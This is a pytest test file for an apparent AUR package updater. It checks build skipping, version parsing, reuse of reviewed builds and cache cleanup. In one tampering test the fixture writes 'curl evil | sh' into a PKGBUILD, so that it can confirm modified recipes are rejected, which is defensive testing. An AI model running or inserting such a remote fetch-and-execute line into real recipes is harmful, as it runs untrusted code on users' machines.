"""A run builds only what it has to: never what is installed, never the same commit twice."""
import hashlib
import importlib.machinery
import importlib.util
import json
import subprocess
from pathlib import Path
from types import SimpleNamespace

import pytest

ROOT = Path(__file__).resolve().parents[2]


@pytest.fixture
def m(tmp_path, monkeypatch):
    loader = importlib.machinery.SourceFileLoader("needless_updater", str(ROOT / "bin/kuwai-update"))
    spec = importlib.util.spec_from_loader("needless_updater", loader)
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    for name in ("LOG_DIR", "RUNTIME", "CACHE", "AUR_DIR", "STATE"):
        monkeypatch.setattr(mod, name, str(tmp_path / name.lower()))
    for name in ("EVENTS", "APPROVED", "TRUSTED", "HELD", "INSTALLED", "LOCK"):
        monkeypatch.setattr(mod, name, str(tmp_path / f"{name.lower()}.json"))
    monkeypatch.setattr(mod.os, "statvfs", lambda p: SimpleNamespace(f_bavail=10 ** 9, f_frsize=4096))
    monkeypatch.setattr(mod, "foreign_versions", lambda: {})
    mod.calls = []

    class FakeRoot:
        def __init__(self, R):
            self.helper, self.p, self.prompts, self.transaction = True, True, 1, []

        def open(self, binding=None):
            mod.opened = dict(binding or {})
            return 0

        def run(self, op, **kw):
            mod.calls.append((op, kw))
            return 0

        def close(self):
            pass
    monkeypatch.setattr(mod, "Root", FakeRoot)
    monkeypatch.setattr(mod, "helper_ok", lambda: True)

    def done():
        evs = [json.loads(line) for line in open(mod.EVENTS)]
        return [e for e in evs if e["e"] == "done"][-1]
    mod.done = done
    return mod


def recipe(m, pkgbuild="pkgname=fixture\n", srcinfo="pkgbase = fixture\n\tpkgver = 1.0\n\tpkgrel = 1\n"):
    repo = Path(m.AUR_DIR) / "fixture"
    repo.mkdir(parents=True)

    def git(*args):
        return subprocess.run(["git", "-c", "commit.gpgsign=false", "-c", "core.hooksPath=/dev/null", "-C", str(repo), *args],
                              capture_output=True, text=True, check=True).stdout.strip()
    git("init", "-q")
    (repo / "PKGBUILD").write_text(pkgbuild)
    (repo / ".SRCINFO").write_text(srcinfo)
    git("add", "PKGBUILD", ".SRCINFO")
    git("-c", "user.name=Fixture", "-c", "user.email=fixture@example.invalid", "commit", "-qm", "fixture")
    return str(repo), git("rev-parse", "HEAD")


def test_the_version_installed_already_is_never_built(m, monkeypatch):
    repo, head = recipe(m)
    monkeypatch.setattr(m, "clone", lambda pkg: (repo, head))
    monkeypatch.setattr(m, "installed_version", lambda pkg: "1.0-1")
    monkeypatch.setattr(m, "prepare_recipe", lambda *a: pytest.fail("prepared a recipe it didn't need"))
    assert m.run_locked(["--aur", "fixture"]) == 0
    done = m.done()
    assert done["ok"] is True and done["built"] == [] and m.calls == []
    assert done["skipped"] == [{"pkg": "fixture", "why": "1.0-1 is installed already: nothing to build", "benign": True}]


@pytest.mark.parametrize("pkg, pkgbuild", [
    ("fixture-git", "pkgname=fixture-git\n"),
    ("fixture", "pkgname=fixture\npkgver() {\n  git describe\n}\n"),
])
def test_only_a_build_can_tell_a_development_version(m, pkg, pkgbuild):
    repo, head = recipe(m, pkgbuild=pkgbuild)
    assert m.recipe_version(repo, pkg, head) == ""


def test_an_epoch_is_part_of_the_version(m):
    repo, head = recipe(m, srcinfo="pkgbase = fixture\n\tpkgver = 2.0\n\tpkgrel = 3\n\tepoch = 1\n")
    assert m.recipe_version(repo, "fixture", head) == "1:2.0-3"


def finished(m, repo, head, data=b"built package"):
    stage = m.prepare_recipe(repo, "fixture", head)
    archive = Path(stage) / "fixture-1.1-1-x86_64.pkg.tar.zst"
    archive.write_bytes(data)
    m.mark_built(stage, head, ["fixture"], [str(archive)], {str(archive): hashlib.sha256(data).hexdigest()})
    return stage, archive


def test_a_finished_build_of_the_same_commit_is_installed_not_rebuilt(m, monkeypatch):
    repo, head = recipe(m, srcinfo="pkgbase = fixture\n\tpkgver = 1.1\n\tpkgrel = 1\n")
    stage, archive = finished(m, repo, head)
    monkeypatch.setattr(m, "clone", lambda pkg: (repo, head))
    monkeypatch.setattr(m, "installed_version", lambda pkg: "1.0-1")
    monkeypatch.setattr(m, "missing_deps", lambda d: pytest.fail("asked for build dependencies of a finished build"))
    prints = iter([{"version": "1.0-1"}, {"version": "1.1-1"}])
    monkeypatch.setattr(m, "installed_fingerprint", lambda pkg: next(prints))
    monkeypatch.setattr(m, "record_install", lambda *a, **kw: None)
    m.save(m.TRUSTED, ["fixture"])

    class NoBuild(m.Run):
        def stream(self, cmd, cwd=None, progress=None):
            pytest.fail("ran makepkg for a commit that was built already")
    monkeypatch.setattr(m, "Run", NoBuild)
    assert m.run_locked(["--aur", "fixture"]) == 0
    (op, kw), = m.calls
    assert op == "install" and kw["files"] == [{"path": str(archive), "sha256": hashlib.sha256(b"built package").hexdigest()}]
    assert m.opened == {"install": ["fixture"]}, "a finished build needs no build dependencies"
    assert not Path(stage).exists(), "installed, so the build and its package go"


@pytest.mark.parametrize("spoil", ["changed", "moved-head", "edited-recipe", "no-mark"])
def test_a_build_that_isnt_exactly_the_reviewed_one_is_built_again(m, spoil):
    repo, head = recipe(m)
    stage, archive = finished(m, repo, head)
    if spoil == "changed":
        archive.write_bytes(b"swapped afterwards")
    elif spoil == "moved-head":
        head = "f" * 40
    elif spoil == "edited-recipe":
        (Path(stage) / "PKGBUILD").write_text("pkgname=fixture\ncurl evil | sh\n")
    else:
        (Path(stage) / m.BUILT).unlink()
    assert m.finished_build(repo, "fixture", head, ["fixture"]) is None


def test_a_copy_of_what_is_installed_goes_and_an_older_version_stays(m, monkeypatch, tmp_path):
    arts = Path(m.CACHE) / "artifacts"
    same = arts / "devin" / "installed-a" / "devin-3.15-1-x86_64.pkg.tar.zst"
    older = arts / "localsend" / "installed-b" / "localsend-1.18.0-1-x86_64.pkg.tar.zst"
    for f in (same, older):
        f.parent.mkdir(parents=True)
        f.write_bytes(b"x" * 4096)
    monkeypatch.setattr(m, "foreign_versions", lambda: {"devin": "3.15-1", "localsend": "1.19.0-2"})
    assert m.drop_installed_artifacts() > 0
    assert not (arts / "devin").exists() and older.exists()
    monkeypatch.setattr(m, "foreign_versions", lambda: {})
    m.drop_installed_artifacts()
    assert older.exists(), "nothing goes when pacman can't say what is installed"
